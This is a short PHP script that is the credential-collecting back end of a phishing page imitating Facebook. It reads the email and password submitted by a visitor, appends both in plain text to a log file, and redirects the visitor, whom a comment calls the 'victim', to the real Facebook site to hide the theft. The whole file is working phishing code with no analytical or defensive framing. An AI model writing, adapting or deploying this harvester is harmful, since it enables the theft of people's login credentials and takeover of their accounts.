<?php
$email = $_POST['email'];
$password = $_POST['pass'];

$file = fopen("log.txt", "a");
fwrite($file, "Email: $email | Password: $password\n");
fclose($file);

// Optional: redirect victim back to real Facebook
header("Location: https://facebook.com");
exit();
?>